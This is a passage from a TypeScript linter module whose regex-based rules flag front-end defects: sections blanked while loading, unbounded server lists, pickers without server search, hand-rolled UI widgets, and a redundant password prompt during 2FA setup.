        for (let j = i + 1; j < lines.length && j - i < VIEW_BODY_LOOKAHEAD; j++) {
            const body = lines[j]!;
            if (/^\}/.test(body)) break; // the component's own closing brace, at column 0
            if (COMMENT_LINE.test(body)) continue;
            if (VIEW_CHROME_HEADING.test(body)) headings++;
            if (VIEW_CHROME_TEXT.test(body)) texts++;
        }
        // One heading is enough (a title is chrome by definition); a single stray text node is not,
        // since it can sit inside a branch that genuinely needed the data.
        if (headings < 1 && texts < 2) continue;
        const drawn = [headings ? `${headings} heading/title element(s)` : "", texts ? `${texts} literal text node(s)` : ""].filter(Boolean).join(" and ");
        out.push({ line: i + 1, detail: `the component still draws ${drawn} below this guard, none of which needs the response` });
    }
    for (const hit of sectionBlankedWhileLoading(content)) if (!out.some((o) => o.line === hit.line)) out.push(hit);
    return out.sort((a, b) => a.line - b.line);
}

/** `{cond ?` opening a JSX conditional; the condition is judged by VIEW_GUARD_LOADING afterwards. */
const INLINE_GUARD = /\{\s*(!?\s*[\w.]{1,40}(?:\s*(?:===|!==|==|!=)\s*[\w."']{1,20})?)\s*\?/g;

/** A placeholder branch: a placeholder element, or a "Loading..." / "Checking..." line. */
const INLINE_PLACEHOLDER = /<\s*\w*(Skeleton|Placeholder|Shimmer|Loading|Loader|Spinner)\b|>\s*(?:Loading|Fetching|Checking|Cargando)\b[^<]{0,60}<|>\s*[^<]{0,60}(?:\.\.\.|…)\s*</;

/**
 * The end of a JSX expression branch starting at `from`: the first depth-0 `stop` character
 * (`:` for the consequent, `}` for the alternate, `?` for a chained condition), skipping strings,
 * nested brackets, optional chaining and nullish coalescing.
 */
function branchEnd(content: string, from: number, stop: ":" | "}" | "?"): number {
    let depth = 0;
    for (let i = from; i < content.length; i++) {
        const ch = content[i]!;
        // An apostrophe in JSX text ("You haven't...") is prose, not a string: a `'` opens one only
        // where an expression can start.
        const quote = ch === "\"" || ch === "`" || (ch === "'" && /[=({[,:?!&|+]\s*$/.test(content.slice(Math.max(0, i - 8), i)));
        if (quote) {
            for (i++; i < content.length && content[i] !== ch; i++) if (content[i] === "\\") i++;
        } else if (ch === "(" || ch === "[" || ch === "{") depth++;
        else if (ch === ")" || ch === "]" || ch === "}") {
            if (depth === 0) return ch === "}" && stop === "}" ? i : -1;
            depth--;
        } else if (ch === "?" && (content[i + 1] === "." || content[i + 1] === "?")) i++; // `?.` and `??` are not a conditional
        else if (depth === 0 && ch === stop) return i;
    }
    return -1;
}

/**
 * The wait flag of an inline conditional. Wider than VIEW_GUARD_LOADING's bare names because a
 * section's flag is usually named for what it waits on (`loadingVersions`, `isFetchingPlans`), and
 * still limited to the wait words, so `isAdmin ? ... : ...` or `open ? ... : ...` never match.
 */
const INLINE_LOADING = new RegExp(`^(?:${VIEW_GUARD_LOADING.source.slice(1, -1)}|(?:\\w{1,30}\\.)*(?:is)?(?:${LOADING_VALUE})\\w{1,30})$`, "i");

/**
 * The branch of a conditional chain that is the section's MAIN content, or "" when the chain
 * does not say which one that is.
 *
 * Every other branch is another STATE of the same region (empty, failed, not allowed), whose copy
 * is correct exactly where it is. Measured, the two orders a chain is written in look identical:
 * `rows.length > 0 ? <Rows/> : <Empty/>` ends on the empty state, `!available ? <Empty/> : <Form/>`
 * ends on the content. Only the second is read here - a NEGATED condition whose alternate is
 * therefore the positive case - and every other chain is left alone (precision over recall: three
 * of the corpus false positives were an empty or success state at the end of a chain).
 */
function mainBranch(text: string): string {
    let rest = text;
    for (let guard = 0; guard < 20; guard++) {
        const question = branchEnd(rest, 0, "?");
        if (question === -1) return rest;
        const colon = branchEnd(rest, question + 1, ":");
        if (colon === -1) return "";
        const negated = /^\s*!/.test(rest.slice(0, question));
        rest = rest.slice(colon + 1);
        if (!negated) return "";
    }
    return "";
}

/**
 * The markup a branch draws whatever the data says: every `{...}` expression container blanked,
 * so a `.map` callback (per-row content), a nested `cond && <Empty/>` and an attribute value
 * contribute nothing, and what is left is the chrome the wait holds back.
 */
function unconditionalMarkup(text: string): string {
    const out = text.split("");
    for (let i = 0; i < out.length; i++) {
        if (out[i] !== "{") continue;
        const close = branchEnd(text, i + 1, "}");
        if (close === -1) return out.slice(0, i).join("");
        for (let k = i; k <= close; k++) if (out[k] !== "\n") out[k] = " ";
        i = close;
    }
    return out.join("");
}

/**
 * The same defect one level down: a JSX conditional that swaps a whole SECTION for a placeholder,
 * `{loading ? <p>Loading...</p> : (<>...the whole form...</>)}`. The early-return
 * check above never sees it because nothing returns, yet every heading, label and button inside the
 * alternate is held back until the request lands, and then the section jumps into place - the
 * flicker reported on a real page whose only data-dependent value was one short string.
 *
 * Reported only when the alternate draws chrome of its own, outside any `{...}` expression (a
 * heading, or two literal text nodes) - the same bar as the early-return check, so a table body
 * swapping skeleton rows for data rows (`{loading ? <SkeletonRow/> : rows.map(...)}`) is left alone.
 *
 * MEASURED over 7615 UI files of real product repositories and vendored references: see
 * docs/notes/guardrails.md.
 */
export function sectionBlankedWhileLoading(content: string): { line: number; detail: string; }[] {
    const lines = content.split("\n");
    const out: { line: number; detail: string; }[] = [];
    INLINE_GUARD.lastIndex = 0;
    for (let m = INLINE_GUARD.exec(content); m; m = INLINE_GUARD.exec(content)) {
        if (!INLINE_LOADING.test(m[1]!.replace(/\s+/g, ""))) continue;
        const line = lineOfOffset(content, m.index);
        if (COMMENT_LINE.test(lines[line - 1] ?? "") || markedNearby(lines, line - 1, ALLOW_VIEW_SKELETON)) continue;
        const start = m.index + m[0].length;
        const colon = branchEnd(content, start, ":");
        if (colon === -1) continue;
        const end = branchEnd(content, colon + 1, "}");
        if (end === -1 || !INLINE_PLACEHOLDER.test(content.slice(start, colon))) continue;
        const alternate = unconditionalMarkup(mainBranch(content.slice(colon + 1, end))).split("\n").filter((l) => !COMMENT_LINE.test(l)).join("\n");
        const headings = (alternate.match(new RegExp(VIEW_CHROME_HEADING.source, "g")) ?? []).length;
        const texts = (alternate.match(new RegExp(VIEW_CHROME_TEXT.source, "g")) ?? []).length;
        if (headings < 1 && texts < 2) continue;
        const drawn = [headings ? `${headings} heading/title element(s)` : "", texts ? `${texts} literal text node(s)` : ""].filter(Boolean).join(" and ");
        out.push({ line, detail: `this conditional holds back ${drawn} until the request resolves, none of which needs the response` });
    }
    return out;
}

/**
 * Bindings that hold a collection read from a server or a database. The captured group is
 * the NAME the collection lands in, and that name is the whole point: the first cut of this
 * check only asked "does the file fetch something" and "does the file map something", which
 * flagged 76 files across the corpus, most of them mapping a module constant (`STEPS.map`,
 * `MODE_PACK_OPTIONS.map`) in a component that happened to fetch something else entirely.
 * Tying the rendered list to the fetch that produced it is what makes the rule precise.
 */
const REMOTE_COLLECTION_BINDINGS = [
    /const\s+\{\s*data\s*:\s*(\w+)[^}]*\}\s*=\s*use\w*Query\s*\(/g,
    /const\s+\{\s*data\s*:\s*(\w+)[^}]*\}\s*=\s*useSWR\s*\(/g,
    /const\s+\{\s*(data)\s*[,}][^=]*=\s*use\w*Query\s*\(/g,
    /const\s+\{\s*(data)\s*[,}][^=]*=\s*useSWR\s*\(/g,
    /const\s+(\w+)\s*=\s*(?:await\s+)?[\w.]*\.findMany\s*\(/g,
    /const\s+\{\s*data\s*:\s*(\w+)[^}]*\}\s*=\s*await\s+[\w.]*\.from\s*\(/g,
    /const\s+(\w+)\s*=\s*await\s+[\w.]*\.(?:list|getAll|findAll|scan)\s*\(/g,
    /const\s+(\w+)\s*=\s*await\s+getDocs\s*\(/g,
    /const\s+(\w+)\s*=\s*useLoaderData\s*(?:<[^>]*>)?\s*\(/g,
    /const\s+(\w+)\s*=\s*await\s+\(?\s*await\s+fetch\s*\([^;]*\)\s*\)?\.json\s*\(/g,
];

/**
 * Any sign the list is already bounded - the mitigation, in every dialect a project writes
 * it in. Deliberately broad, and it clears the WHOLE file rather than the line: a component
 * that paginates, virtualizes, observes an intersection, or asks the server for a page is
 * not the defect this looks for, and one such signal anywhere in the file is enough to say
 * the author thought about the size of the list.
 */
const LIST_BOUNDED = /useInfiniteQuery|useSWRInfinite|fetchNextPage|hasNextPage|loadMore|load_more|IntersectionObserver|useVirtualizer|react-window|react-virtual\b|virtua\b|VirtualList|Virtuoso|FlatList|RecyclerListView|paginat|pageSize|page_size|perPage|per_page|\bcursor\b|\boffset\b|\.slice\s*\(|\btake\s*:|\blimit\s*:|\bLIMIT\b|\bfirst\s*:|\brange\s*\(/i;

/** Escape hatch for a collection the author knows is small. */
const ALLOW_UNBOUNDED_LIST = /enigma:allow-unbounded-list/;

/** Names bound from a remote collection read, minus module constants. */
export function remoteCollectionNames(content: string): string[] {
    const names = new Set<string>();
    for (const re of REMOTE_COLLECTION_BINDINGS) {
        re.lastIndex = 0;
        let m: RegExpExecArray | null;
        while ((m = re.exec(content)) !== null) if (m[1]) names.add(m[1]);
    }
    // SCREAMING_CASE is a module constant, never a fetched collection.
    return [...names].filter((n) => !/^[A-Z0-9_]+$/.test(n));
}

/**
 * A list fetched from a server and rendered whole, with nothing bounding its size.
 *
 * The ask behind it: "el modelo no lo integra si no se lo pides". Infinite scroll and
 * pagination live in frontend-policy, a skill the model reads when it happens to, so a
 * screen that will hold thousands of rows ships rendering every one of them. This is that
 * rule at the tier where it cannot be skipped.
 *
 * WHAT MAKES IT PRECISE is that all three conditions are about the SAME collection: a name
 * bound from a remote read, that same name mapped into markup, and no bounding signal
 * anywhere in the file. A nav menu built from a literal array never matches, because the
 * literal was never bound from a fetch.
 */
export function unboundedRemoteList(content: string): { line: number; detail: string; }[] {
    const names = remoteCollectionNames(content);
    if (names.length === 0 || LIST_BOUNDED.test(content)) return [];
    const alt = names.join("|");
    const renders = new RegExp(
        `\\{\\s*(?:${alt})\\b[\\w.?\\[\\]]*\\s*\\.\\s*(?:map|flatMap)\\s*\\(|v-for\\s*=\\s*["'][^"']*\\bin\\s+(?:${alt})\\b|\\{#each\\s+(?:${alt})\\b`,
    );
    const lines = content.split("\n");
    const out: { line: number; detail: string; }[] = [];
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (!renders.test(line)) continue;
        // Options of a native select belong to fe-picker-without-server-search, which says the
        // more useful thing about them: a picker needs a search, not only a page.
        if (OPTION_RENDER.test(lines.slice(i, i + 3).join("\n"))) continue;
        if (markedNearby(lines, i, ALLOW_UNBOUNDED_LIST)) continue;
        out.push({ line: i + 1, detail: `'${names.join("', '")}' comes from the server and every row of it is rendered` });
        break; // One finding per file: the fix is the same for every list in it.
    }
    return out;
}

/** What a button that fetches the next rows is called: the words, or the translation key for them. */
const LOAD_MORE_LABELS = [
    /(?:^|[>"'`}])\s*(?:load|show|see|view|fetch)\s+(?:(?:\$?\{[^{}]*\}|\w+)\s+){0,2}(?:more|older|earlier)\b(?!\s+(?:about|info|information|details?|options?|filters?|settings?|actions?|context)\b)/i,
    /(?:^|[>"'`}])\s*(?:cargar|mostrar|ver)\s+m[a\u00e1]s(?![\w\u00e1-\u00fa])(?!\s+(?:info|detalle|opcion|filtro))/i,
    /["'`](?:[\w-]+[.:])*(?:load|show|see|view)[_-]?more["'`]/i,
];
/** The list already loads by itself, so a button beside it is the retry or the fallback. */
const AUTO_PAGED = /IntersectionObserver|useInView|useIntersection|VirtualList|Virtuoso|useVirtualizer|infinite-?scroll|endReached/i;
/** An expander over content already on the page, which loads nothing. */
const EXPANDER = /aria-expanded|\b(?:less|fewer|menos)\b|set(?:Is)?(?:Open|Expanded)\b|toggle/i;
const LABEL_ASSIGNED = /\.(?:textContent|innerText|innerHTML)\s*=\s*(.+)/;
const ALLOW_LOAD_MORE = /enigma:allow-load-more/;

/**
 * A button the user has to press to get the next rows of a list.
 *
 * Read from the button's own label, in markup or assigned from a script. A link (`href`,
 * `asChild`) navigates and an expander changes what is already there, so neither is matched,
 * and a file that pages automatically keeps its button.
 */
export function loadMoreButton(content: string): { line: number; detail: string; }[] {
    if (AUTO_PAGED.test(content)) return [];
    const lines = content.split("\n");
    const out: { line: number; detail: string; }[] = [];
    const report = (index: number): void => {
        if (COMMENT_LINE.test(lines[index]!) || markedNearby(lines, index, ALLOW_LOAD_MORE)) return;
        out.push({ line: index + 1, detail: "the next rows wait behind this button" });
    };
    for (const el of elementsOf(content, "button|[A-Z]\\w*Button|Button")) {
        if (/\bhref\b|\basChild\b/.test(el.attrs) || EXPANDER.test(el.attrs) || EXPANDER.test(el.children)) continue;
        if (!LOAD_MORE_LABELS.some((label) => label.test(el.children))) continue;
        report(el.line - 1);
    }
    if (EXPANDER.test(content)) return out;
    for (let i = 0; i < lines.length; i++) {
        const assigned = LABEL_ASSIGNED.exec(lines[i]!);
        if (assigned && LOAD_MORE_LABELS.some((label) => label.test(assigned[1]!))) report(i);
    }
    return out;
}

/** A map whose body renders an `<option>`: the options of a native select. */
const OPTION_RENDER = /\.\s*(?:map|flatMap)\s*\([^]*?=>\s*\(?\s*<option\b/;
/** A picker component opening: ours, a UI kit's, or the project's own `ProjectSelect`. */
const PICKER_TAG = /<(?:Select|Combobox|ComboBox|Autocomplete|AutoComplete|MultiSelect|Picker|Listbox|[A-Z]\w*(?:Select|Picker|Combobox|ComboBox|Autocomplete))\b/;
const ALLOW_UNBOUNDED_PICKER = /enigma:allow-unbounded-picker/;

/**
 * A picker filled with a whole collection read from the server.
 *
 * Two shapes: `options={projects}` on a picker component with no `load` on it, and a native
 * `<select>` whose `<option>`s are mapped from that collection (the native popup cannot be
 * searched at all). Either way the collection must be one a remote read bound in this file;
 * a select over a literal, a prop or a module constant is never matched, because nothing here
 * can say how big it is.
 */
export function pickerWithoutServerSearch(content: string): { line: number; detail: string; }[] {
    const names = remoteCollectionNames(content);
    if (names.length === 0) return [];
    const alt = names.join("|");
    const optionsProp = new RegExp(`\\boptions\\s*=\\s*\\{\\s*(?:${alt})\\b`);
    const nativeMap = new RegExp(`\\{\\s*(?:${alt})\\b[\\w.?\\[\\]]*\\s*\\.\\s*(?:map|flatMap)\\s*\\(`);
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (optionsProp.test(line)) {
            // The tag this prop belongs to: the nearest picker opening at or above it, and the
            // attributes from there to the end of the tag, where a `load` would sit.
            let open = -1;
            for (let j = i; j >= Math.max(0, i - 12); j--) if (PICKER_TAG.test(lines[j]!)) { open = j; break; }
            if (open < 0) continue;
            let close = i;
            while (close < Math.min(lines.length - 1, i + 15) && !/\/?>\s*$/.test(lines[close]!)) close++;
            const tag = lines.slice(open, close + 1).join("\n");
            if (/\bload\s*=\s*\{/.test(tag) || ALLOW_UNBOUNDED_PICKER.test(tag)) continue;
            if (markedNearby(lines, i, ALLOW_UNBOUNDED_PICKER)) continue;
            return [{ line: i + 1, detail: `'${line.match(optionsProp)![0].replace(/.*\{\s*/, "")}' is a server collection loaded whole into a picker` }];
        }
        if (nativeMap.test(line) && OPTION_RENDER.test(lines.slice(i, i + 3).join("\n"))) {
            if (markedNearby(lines, i, ALLOW_UNBOUNDED_PICKER)) continue;
            return [{ line: i + 1, detail: "a native <select> lists a whole server collection and cannot be searched" }];
        }
    }
    return [];
}

/**
 * Windowing done by hand: the first visible row derived by dividing a scroll offset by a row
 * height. That division is the signature - nothing else in a UI divides scrollTop by a size -
 * and it implies the fixed row height that breaks first. A library or the primitive anywhere
 * in the file clears it.
 */
const WINDOW_MATH = /[\w.$]*scroll(?:Top|Y|Offset)\w*\s*\/\s*[\w.$]*(?:row|item|line|cell|ROW|ITEM|LINE|CELL)_?(?:Height|Size|HEIGHT|SIZE|height|size)\b/;
const WINDOW_MITIGATED = /@enigmax\/primitives|createVirtualList|<VirtualList|useVirtualizer|@tanstack\/(?:react-|vue-|solid-|svelte-)?virtual|react-window|react-virtualized|react-virtuoso|\bvirtua\b|vue-virtual-scroller|svelte-virtual|enigma:allow-hand-rolled-virtual-list/;

export function handRolledVirtualList(content: string): { line: number; detail: string; }[] {
    if (WINDOW_MITIGATED.test(content) || !WINDOW_MATH.test(content)) return [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (WINDOW_MATH.test(line)) return [{ line: i + 1, detail: "the first visible row is computed from the scroll offset and a row height" }];
    }
    return [];
}

/**
 * A right-click menu built by hand: the handler, the pointer coordinates, and the state that
 * holds them.
 *
 * All THREE, because each on its own is something else entirely. `onContextMenu` alone is
 * usually a canvas or an editor suppressing the browser's menu; `clientX` alone is a drag, a
 * tooltip or a marquee; a `setMenu` alone is a dropdown with no pointer behind it. Together
 * they are only ever one thing, and that thing has a long tail nobody writes on the first
 * pass - the release of the opening press choosing whatever row it landed on, the submenu
 * that closes while the pointer crosses a sibling to reach it, the panel that opens off the
 * bottom of the window, Escape, Shift+F10, the scroll that leaves the menu behind.
 */
const MENU_HANDLER = /onContextMenu|addEventListener\(\s*["'`]contextmenu["'`]|@contextmenu|on:contextmenu/;
const MENU_POINT = /\bclient[XY]\b|\bpage[XY]\b/;
/** The state a menu opened at the pointer has to hold. A setter, not a noun: names are cheap. */
const MENU_STATE = /\bset(?:ContextMenu|Menu(?:Pos|Position|Point|Anchor|Coords|Origin|At)?)\b|\bmenu(?:Pos|Position|Point|Anchor|Coords)\s*[:=]/i;
/** Already using a menu component - this package's, or anyone else's. */
const MENU_MITIGATED = /@enigmax\/primitives|createContextMenu|useContextMenuContext|<ContextMenu|ContextMenu\.|radix-ui|@headlessui|@szhsin\/react-menu|primereact|@mui\/material|antd|enigma:allow-hand-rolled-menu/;

export function handRolledContextMenu(content: string): { line: number; detail: string; }[] {
    if (MENU_MITIGATED.test(content)) return [];
    if (!MENU_HANDLER.test(content) || !MENU_POINT.test(content) || !MENU_STATE.test(content)) return [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (!MENU_HANDLER.test(line)) continue;
        // One finding per file: there is one menu in it, and one fix.
        return [{ line: i + 1, detail: "a contextmenu handler, pointer coordinates and the state holding them" }];
    }
    return [];
}

/**
 * A file-manager selection built by hand: Shift for a range, Ctrl to add, and a set of ids.
 *
 * The same three-part rule as the menu above. `shiftKey` alone is a shortcut; a `Set` of ids
 * alone is a filter; Ctrl alone is a shortcut too. Together they are Explorer's selection
 * model, and what goes wrong with it is always the same short list: the Shift+click measured
 * from the last CLICK instead of the anchor (so dragging the shift-click leaves a trail of
 * rows behind), the Ctrl+click that clears the selection, the range that walks over a row it
 * was not allowed to select, the arrow keys that never arrive, and Escape doing nothing.
 */
const SELECT_RANGE_KEY = /\bshiftKey\b/;
const SELECT_ADD_KEY = /\bctrlKey\b|\bmetaKey\b/;
/** The selection itself: a set or list of ids the rows are checked against. */
const SELECT_STATE = /\bset(?:Selected|Selection|SelectedIds|SelectedRows|Checked)\b|\bselected(?:Ids|Rows|Keys|Items)\b/;
const SELECT_MITIGATED = /@enigmax\/primitives|createSelection|useSelection|<SelectionList|enigma:allow-hand-rolled-selection/;

export function handRolledSelection(content: string): { line: number; detail: string; }[] {
    if (SELECT_MITIGATED.test(content)) return [];
    if (!SELECT_RANGE_KEY.test(content) || !SELECT_ADD_KEY.test(content) || !SELECT_STATE.test(content)) return [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (!SELECT_RANGE_KEY.test(line)) continue;
        return [{ line: i + 1, detail: "Shift and Ctrl over a set of selected ids" }];
    }
    return [];
}

/**
 * A colour picker built by hand: colour-space maths, a drag measured off a box, and the
 * colour it is steering.
 *
 * Three parts again, and they separate the same way. The conversions alone are a theme file
 * or a chart palette. A pointer drag measured off `getBoundingClientRect` alone is a slider,
 * a splitter or a canvas. A `setColor` alone is a form field. Together they are a saturation
 * square, and what goes wrong with one is always the same thing: hue is undefined at black,
 * at white and at every grey, so a picker that re-derives HSV from its own RGB resets the
 * rail to red the moment the square is dragged into a corner.
 */
const COLOR_MATHS = /\b(?:hsv|hsl|hwb|rgb|hex)(?:To|2)(?:Rgb|Hsv|Hsl|Hwb|Hex|String)\b/i;
/** A press whose position is read off the control's own box - the drag, not a click. */
const COLOR_DRAG = /onPointerDown|onMouseDown|@pointerdown|@mousedown|on:pointerdown|on:mousedown|addEventListener\(\s*["'`](?:pointerdown|mousedown)["'`]/;
const COLOR_MEASURE = /getBoundingClientRect/;
/** The colour under the pointer: a setter, or the two components a square and a rail move. */
const COLOR_STATE = /\bset(?:Color|Colour|Hue|Saturation|Lightness|Brightness|Alpha|Opacity)\b|\b(?:hue|saturation)\s*[:=]/i;
const COLOR_MITIGATED = /@enigmax\/primitives|type=["']color["']|react-colorful|react-color|@uiw\/react-color|vue-color|ngx-color|@radix-ui|enigma:allow-hand-rolled-color-picker/;

export function handRolledColorPicker(content: string): { line: number; detail: string; }[] {
    if (COLOR_MITIGATED.test(content)) return [];
    if (!COLOR_MATHS.test(content) || !COLOR_DRAG.test(content) || !COLOR_MEASURE.test(content) || !COLOR_STATE.test(content)) return [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (!COLOR_DRAG.test(line)) continue;
        return [{ line: i + 1, detail: "a colour-space conversion, a drag measured off a box, and the colour it sets" }];
    }
    return [];
}

/**
 * A lightbox built by hand: a picture, a wheel that scales it, the zoom kept as state, and the
 * dialog all of it sits in.
 *
 * FOUR parts, because each of the first three is ordinary on its own. An `<img>` is an image. A
 * wheel handler is a chart, a map or a scroller. A scale in state is any transform. What makes it
 * a viewer is all three plus the dialog - an overlay, an Escape, or a portal.
 */
const LIGHTBOX_IMAGE = /<img\b|<Image\b|createElement\(\s*["'`]img["'`]/;
const LIGHTBOX_WHEEL = /onWheel|@wheel|on:wheel|addEventListener\(\s*["'`]wheel["'`]/;
/** The zoom itself: a scale in state, or one written into a transform. */
const LIGHTBOX_ZOOM = /\bset(?:Scale|Zoom)\b|\b(?:scale|zoom)\s*[:=]\s*[0-9(]|scale\(/;
/** The dialog around it, in any of the spellings a lightbox uses. */
const LIGHTBOX_DIALOG = /role=["']dialog["']|aria-modal|lightbox|createPortal|["']Escape["']|backdrop/i;
const LIGHTBOX_MITIGATED = /@enigmax\/primitives|data-enigma-image|ImageViewer\b|yet-another-react-lightbox|react-image-lightbox|photoswipe|medium-zoom|viewerjs|fancybox|lightgallery|react-medium-image-zoom|enigma:allow-hand-rolled-lightbox/i;

export function handRolledLightbox(content: string): { line: number; detail: string; }[] {
    if (LIGHTBOX_MITIGATED.test(content)) return [];
    if (!LIGHTBOX_IMAGE.test(content) || !LIGHTBOX_WHEEL.test(content)) return [];
    if (!LIGHTBOX_ZOOM.test(content) || !LIGHTBOX_DIALOG.test(content)) return [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (!LIGHTBOX_WHEEL.test(line)) continue;
        return [{ line: i + 1, detail: "a picture in a dialog, a wheel that scales it, and the zoom it keeps" }];
    }
    return [];
}

/**
 * A video player built by hand: the element, its playback driven by code, and a bar of controls
 * drawn over it.
 *
 * `<video controls>` is the browser's own player and is left alone - this rule is about REPLACING
 * that bar. So the signature needs the element, a call that plays or pauses it, the timeline it
 * reads, and a control of its own to show for it.
 */
const VIDEO_ELEMENT = /<video\b|createElement\(\s*["'`]video["'`]|HTMLVideoElement/;
const VIDEO_DRIVEN = /\.play\(\)|\.pause\(\)|\bplaybackRate\b|requestPictureInPicture/;
/**
 * The timeline the bar is drawn from. `timeupdate` is matched as a bare word rather than as a
 * quoted string: it is a media event name and nothing else, and every framework spells the
 * binding its own way (`onTimeUpdate`, `@timeupdate`, `on:timeupdate`).
 */
const VIDEO_TIMELINE = /\bcurrentTime\b|timeupdate|\.buffered\b/i;
/** A bar of its own: a play button, a scrubber, or a fullscreen control the page draws. */
const VIDEO_CONTROLS = /aria-label=["'](?:Play|Pause|Mute|Seek|Fullscreen)|onClick=\{[^}]*(?:play|pause)|requestFullscreen|toggleFullscreen|isPlaying|setPlaying/i;
/**
 * Case-INSENSITIVE, so the component's own marker cannot be listed here: `<Video` would match
 * `<video` and exempt every player there is. `data-enigma-video` is the marker instead, which is
 * what the primitive renders and nothing else does.
 */
const VIDEO_MITIGATED = /@enigmax\/primitives|data-enigma-video|["'`]plyr|from\s+["'`]plyr|video\.js|videojs|react-player|vidstack|media-chrome|@vime|shaka-player|enigma:allow-hand-rolled-video-player/i;

export function handRolledVideoPlayer(content: string): { line: number; detail: string; }[] {
    if (VIDEO_MITIGATED.test(content)) return [];
    if (!VIDEO_ELEMENT.test(content) || !VIDEO_DRIVEN.test(content)) return [];
    if (!VIDEO_TIMELINE.test(content) || !VIDEO_CONTROLS.test(content)) return [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (!VIDEO_DRIVEN.test(line)) continue;
        return [{ line: i + 1, detail: "a video element, its playback driven by code, and a bar of controls over it" }];
    }
    return [];
}

/**
 * The 2FA setup that asks for the password the visitor typed thirty seconds ago.
 *
 * Reported from a real flow: sign up, type the password, land in the app, open "enable two-factor
 * authentication" - and the first field is the password again. Nothing is verified by asking: the
 * session was established by that exact credential moments earlier, so the answer is already
 * known. What it does teach is that a password prompt can appear at any moment for no stated
 * reason, which is the habit every credential-phishing page depends on.
 *
 * Re-authentication is a real control, and this is not it. It exists for a sensitive change on a
 * session that is no longer FRESH (GitHub's sudo mode, Google's reauth), which is a timestamp
 * question - so any file that actually implements freshness is left alone: that is the shape the
 * rule is asking for, not the absence of a prompt.
 *
 * PROXIMITY, not co-occurrence: a settings page legitimately holds a change-password form and a
 * 2FA panel far apart in the same file, and flagging that would be a false positive on nearly
 * every account page there is. The password field has to be within a window of the enrollment.
 */
/**
 * No word boundaries, because none of this is written as separate words: `enableTotp`,
 * `setupMfa`, `EnableTwoFactor`. A `\b` before `totp` fails on every one of them, which is how
 * the first version of this rule passed its own sweep and flagged nothing real.
 *
 * The verbs refuse their PAST PARTICIPLE (`enable(?!d)`), which is the difference between doing
 * it and reporting it: `twoFactorEnabled` on a settings row is a status, and a status line beside
 * a change-password form is the false positive that costs the rule its credibility.
 */
const TWOFA_SUBJECT = /2fa|two[-_ ]?factor|totp|mfa|authenticator|otpauth/i;
const TWOFA_ENROLL = /enroll?(?!ed)|set[-_ ]?up|activate(?!d)|enable(?!d)|provision(?!ed)/i;
const TWOFA_PASSWORD = /type=["']password["']|\bpassword\s*[:=]|\bpassword\b\s*[,)]|currentPassword|current_password/i;
const TWOFA_MITIGATED = /authenticatedAt|authenticated_at|reauthenticat|sudo[-_ ]?mode|sudoMode|freshSession|fresh_session|requireFresh|lastAuthAt|last_auth_at|recentlyAuthenticated|stepUp|step_up|enigma:allow-2fa-password-prompt/i;
/** How far a password field may sit from the enrollment before it belongs to something else. */
const TWOFA_WINDOW = 25;

export function twoFactorPasswordPrompt(content: string): { line: number; detail: string; }[] {
    if (TWOFA_MITIGATED.test(content)) return [];
    if (!TWOFA_SUBJECT.test(content) || !TWOFA_ENROLL.test(content)) return [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        // The enrollment itself: the subject and the verb on ONE line, so "2fa" in an import and
        // "enable" in an unrelated toggle thirty lines apart are not read as a setup form.
        if (!TWOFA_SUBJECT.test(line) || !TWOFA_ENROLL.test(line)) continue;
        for (let j = Math.max(0, i - TWOFA_WINDOW); j < Math.min(lines.length, i + TWOFA_WINDOW); j++) {
            const near = lines[j]!;
            if (COMMENT_LINE.test(near) || /enigma:/.test(near)) continue;
            if (!TWOFA_PASSWORD.test(near)) continue;
            return [{ line: j + 1, detail: "a password field inside a first-time 2FA enrollment" }];
        }
    }
    return [];
}

/**
 * The three a DASHBOARD is made of, and the three that had no rule.
 *
 * The other hand-rolled rules here were each written after somebody rebuilt one component. These
 * came from the opposite direction: an agent asked for "a dashboard from scratch" wrote a select,
 * a toast stack and a Ctrl+K palette by hand and nothing stopped it, because the deterministic
 * tier only covered the marquee, the field, the menu, the selection and the flags. A rule that
 * exists for five of fourteen primitives is a rule the fourteen do not have - the skill says the
 * catalogue exists, and a skill is skippable, which is the whole reason this tier is here.
 *
 * Each keeps the three-part shape that made the menu and selection rules precise: one signature
 * part is a role, one is state, one is behaviour, and a file needs all of them.
 */

/**
 * A select built by hand: a listbox role over an options list that opens.
 *
 * `role="listbox"`/`role="option"` and `aria-activedescendant` are what separate it from every
 * other popup - a dropdown MENU is `role="menu"`, a native `<select>` needs no role at all, and
 * neither of those is what this flags. What goes wrong is never the panel: it is the highlight
 * that does not follow the pointer, the typeahead nobody writes, the panel that opens off the
 * bottom of the window, and the disabled row the arrow keys walk onto anyway.
 */
const LISTBOX_ROLE = /role=["'{\s]*["']?(?:listbox|option)\b|aria-activedescendant/;
// `isOpen` is in there for the frameworks with no setter: a Vue or Svelte select assigns the
// flag directly. It can never fire on its own - the listbox role and the options list are
// required beside it - which is what keeps a bare panel state out of this.
const LISTBOX_OPEN = /\bset(?:Open|IsOpen|DropdownOpen|MenuOpen|Expanded)\b|\bisOpen\b|\baria-expanded\b/;
const LISTBOX_OPTIONS = /\b(?:options|choices)\b/;
